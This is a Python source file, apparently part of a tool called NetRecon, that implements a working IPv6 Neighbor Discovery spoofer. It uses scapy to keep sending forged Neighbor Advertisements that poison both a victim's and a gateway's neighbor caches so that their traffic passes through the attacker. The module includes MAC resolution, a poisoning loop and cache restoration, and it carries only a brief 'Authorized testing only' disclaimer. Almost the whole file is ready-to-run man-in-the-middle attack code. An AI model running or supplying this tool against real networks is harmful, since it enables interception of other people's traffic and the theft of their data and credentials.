"""
NetRecon — IPv6 NDP (Neighbor Discovery Protocol) Spoofer
Poisons IPv6 neighbor caches to position attacker between victim and gateway.

How it works (simple explanation)
-----------------------------------
IPv6 has no ARP — instead it uses Neighbor Discovery Protocol (NDP).
When device A wants to talk to device B on the same network, it sends
an ICMPv6 "Neighbor Solicitation": "Who has fe80::1? Tell fe80::100"

The response is a "Neighbor Advertisement" from the owner: "I have fe80::1"

We spoof Neighbor Advertisement packets:
  • Tell the VICTIM that the GATEWAY's IPv6 address = OUR MAC
  • Tell the GATEWAY that the VICTIM's IPv6 address = OUR MAC

Both now send all traffic to us → full MITM on IPv6 networks.

This is critical because many networks are "dual-stack" (IPv4+IPv6).
Users may be protected against ARP spoofing on IPv4 but forget about IPv6.

⚠  Requires being on same link as victim (same L2 segment).
⚠  Authorized testing only.
"""

from __future__ import annotations

import atexit
import re
import signal
import subprocess
import threading
import time
from typing import Callable, Optional


def _get_local_mac(interface: str) -> str:
    """Get the MAC address of the local interface."""
    try:
        r = subprocess.run(
            ["ip", "link", "show", interface],
            capture_output=True, text=True, timeout=3,
        )
        m = re.search(r"link/ether ([\da-fA-F:]{17})", r.stdout)
        if m:
            return m.group(1).upper()
    except Exception:
        pass
    try:
        from scapy.all import get_if_hwaddr
        return get_if_hwaddr(interface).upper()
    except Exception:
        return "00:00:00:00:00:00"


def _resolve_mac6(ipv6: str, interface: str) -> Optional[str]:
    """Resolve an IPv6 address to its MAC via neighbor discovery."""
    try:
        # Use 'ip neigh show' first (faster)
        r = subprocess.run(
            ["ip", "-6", "neigh", "show", ipv6],
            capture_output=True, text=True, timeout=3,
        )
        for line in r.stdout.splitlines():
            m = re.search(r"lladdr ([\da-fA-F:]{17})", line)
            if m:
                return m.group(1).upper()
    except Exception:
        pass
    # Scapy NDP probe
    try:
        from scapy.all import IPv6, ICMPv6ND_NS, ICMPv6NDOptSrcLLAddr, Ether, srp
        pkt = (
            Ether(dst="33:33:ff:00:00:01")
            / IPv6(dst=ipv6)
            / ICMPv6ND_NS(tgt=ipv6)
            / ICMPv6NDOptSrcLLAddr(lladdr=_get_local_mac(interface))
        )
        answered, _ = srp(pkt, timeout=2, verbose=False, iface=interface)
        if answered:
            return answered[0][1][Ether].src.upper()
    except Exception:
        pass
    return None


# ─────────────────────────────────────────────────────────────────────────────
# NDPSpoofer
# ─────────────────────────────────────────────────────────────────────────────

class NDPSpoofer:
    """IPv6 Neighbor Discovery Protocol MITM poisoner.

    Continuously sends spoofed ICMPv6 Neighbor Advertisement packets to
    poison both the victim's and gateway's IPv6 neighbor caches.

    Usage::

        spoofer = NDPSpoofer(
            victim_ipv6="fe80::aabb:ccdd:eeff:1122",
            gateway_ipv6="fe80::1",
            interface="eth0",
        )
        spoofer.start()
        time.sleep(60)
        spoofer.stop()

    Args:
        victim_ipv6:    Link-local or global IPv6 of the victim.
        gateway_ipv6:   Link-local or global IPv6 of the gateway.
        interface:      Network interface.
        interval:       Seconds between advertisement bursts.
        restore_on_stop: Send correct advertisements on stop().
        on_event:       Callback for status events.
    """

    def __init__(
        self,
        victim_ipv6:      str,
        gateway_ipv6:     str,
        interface:        str = "eth0",
        interval:         float = 3.0,
        restore_on_stop:  bool = True,
        on_event:         Optional[Callable[[str], None]] = None,
    ):
        self.victim_ipv6    = victim_ipv6
        self.gateway_ipv6   = gateway_ipv6
        self.interface      = interface
        self.interval       = interval
        self.restore_on_stop = restore_on_stop
        self.on_event       = on_event

        self._attacker_mac: Optional[str]  = None
        self._victim_mac:   Optional[str]  = None
        self._gateway_mac:  Optional[str]  = None
        self._running       = False
        self._thread:       Optional[threading.Thread] = None
        self._packets_sent  = 0

        atexit.register(self.stop)
        for sig in (signal.SIGINT, signal.SIGTERM):
            try:
                signal.signal(sig, self._sig_handler)
            except (OSError, ValueError):
                pass

    # ── Lifecycle ─────────────────────────────────────────────────────────────

    def resolve(self) -> bool:
        """Resolve MAC addresses for victim and gateway.

        Returns:
            ``True`` if both MACs were successfully resolved.
        """
        self._attacker_mac = _get_local_mac(self.interface)
        self._victim_mac   = _resolve_mac6(self.victim_ipv6, self.interface)
        self._gateway_mac  = _resolve_mac6(self.gateway_ipv6, self.interface)
        return bool(self._victim_mac and self._gateway_mac)

    def start(self) -> None:
        """Resolve MACs and begin continuous NDP poisoning."""
        if not self._victim_mac:
            self.resolve()
        if not self._victim_mac:
            raise RuntimeError(
                f"Could not resolve MAC for victim {self.victim_ipv6}. "
                "Ensure they are reachable and on the same link."
            )
        self._running = True
        self._thread = threading.Thread(
            target=self._loop, daemon=True, name="ndp-spoofer"
        )
        self._thread.start()

    def stop(self) -> None:
        """Stop poisoning and optionally restore neighbor caches."""
        self._running = False
        if self._thread and self._thread.is_alive():
            self._thread.join(timeout=5)
        if self.restore_on_stop:
            self._restore()

    def is_running(self) -> bool:
        return self._running

    @property
    def packets_sent(self) -> int:
        return self._packets_sent

    @property
    def victim_mac(self) -> Optional[str]:
        return self._victim_mac

    @property
    def gateway_mac(self) -> Optional[str]:
        return self._gateway_mac

    # ── Internal ──────────────────────────────────────────────────────────────

    def _loop(self) -> None:
        while self._running:
            try:
                self._poison()
            except Exception:
                pass
            time.sleep(self.interval)

    def _poison(self) -> None:
        """Send one round of spoofed Neighbor Advertisements."""
        from scapy.all import (
            Ether, IPv6, ICMPv6ND_NA, ICMPv6NDOptDstLLAddr, sendp,
        )
        # Tell VICTIM: gateway's IPv6 = our MAC (so victim routes through us)
        pkt_to_victim = (
            Ether(src=self._attacker_mac, dst=self._victim_mac)
            / IPv6(src=self.gateway_ipv6, dst=self.victim_ipv6)
            / ICMPv6ND_NA(
                tgt=self.gateway_ipv6,
                S=1,   # Solicited bit
                O=1,   # Override bit (force cache update)
                R=1,   # Router bit
            )
            / ICMPv6NDOptDstLLAddr(lladdr=self._attacker_mac)
        )
        # Tell GATEWAY: victim's IPv6 = our MAC
        pkt_to_gateway = (
            Ether(src=self._attacker_mac, dst=self._gateway_mac)
            / IPv6(src=self.victim_ipv6, dst=self.gateway_ipv6)
            / ICMPv6ND_NA(
                tgt=self.victim_ipv6,
                S=1, O=1,
            )
            / ICMPv6NDOptDstLLAddr(lladdr=self._attacker_mac)
        )

        sendp(pkt_to_victim,  iface=self.interface, verbose=False)
        sendp(pkt_to_gateway, iface=self.interface, verbose=False)
        self._packets_sent += 2

        if self.on_event:
            try:
                self.on_event(
                    f"Poisoned: victim={self.victim_ipv6} gw={self.gateway_ipv6} "
                    f"(pkts={self._packets_sent})"
                )
            except Exception:
                pass

    def _restore(self) -> None:
        """Send correct Neighbor Advertisements to repair caches."""
        if not (self._victim_mac and self._gateway_mac and self._attacker_mac):
            return
        try:
            from scapy.all import (
                Ether, IPv6, ICMPv6ND_NA, ICMPv6NDOptDstLLAddr, sendp,
            )
            # Restore gateway entry in victim's cache
            restore_victim = (
                Ether(src=self._gateway_mac, dst=self._victim_mac)
                / IPv6(src=self.gateway_ipv6, dst=self.victim_ipv6)
                / ICMPv6ND_NA(tgt=self.gateway_ipv6, S=1, O=1, R=1)
                / ICMPv6NDOptDstLLAddr(lladdr=self._gateway_mac)
            )
            # Restore victim entry in gateway's cache
            restore_gw = (
                Ether(src=self._victim_mac, dst=self._gateway_mac)
                / IPv6(src=self.victim_ipv6, dst=self.gateway_ipv6)
                / ICMPv6ND_NA(tgt=self.victim_ipv6, S=1, O=1)
                / ICMPv6NDOptDstLLAddr(lladdr=self._victim_mac)
            )
            sendp(restore_victim, iface=self.interface, verbose=False, count=4)
            sendp(restore_gw,     iface=self.interface, verbose=False, count=4)
        except Exception:
            pass

    def _sig_handler(self, signum, frame) -> None:
        self.stop()
        raise SystemExit(0)
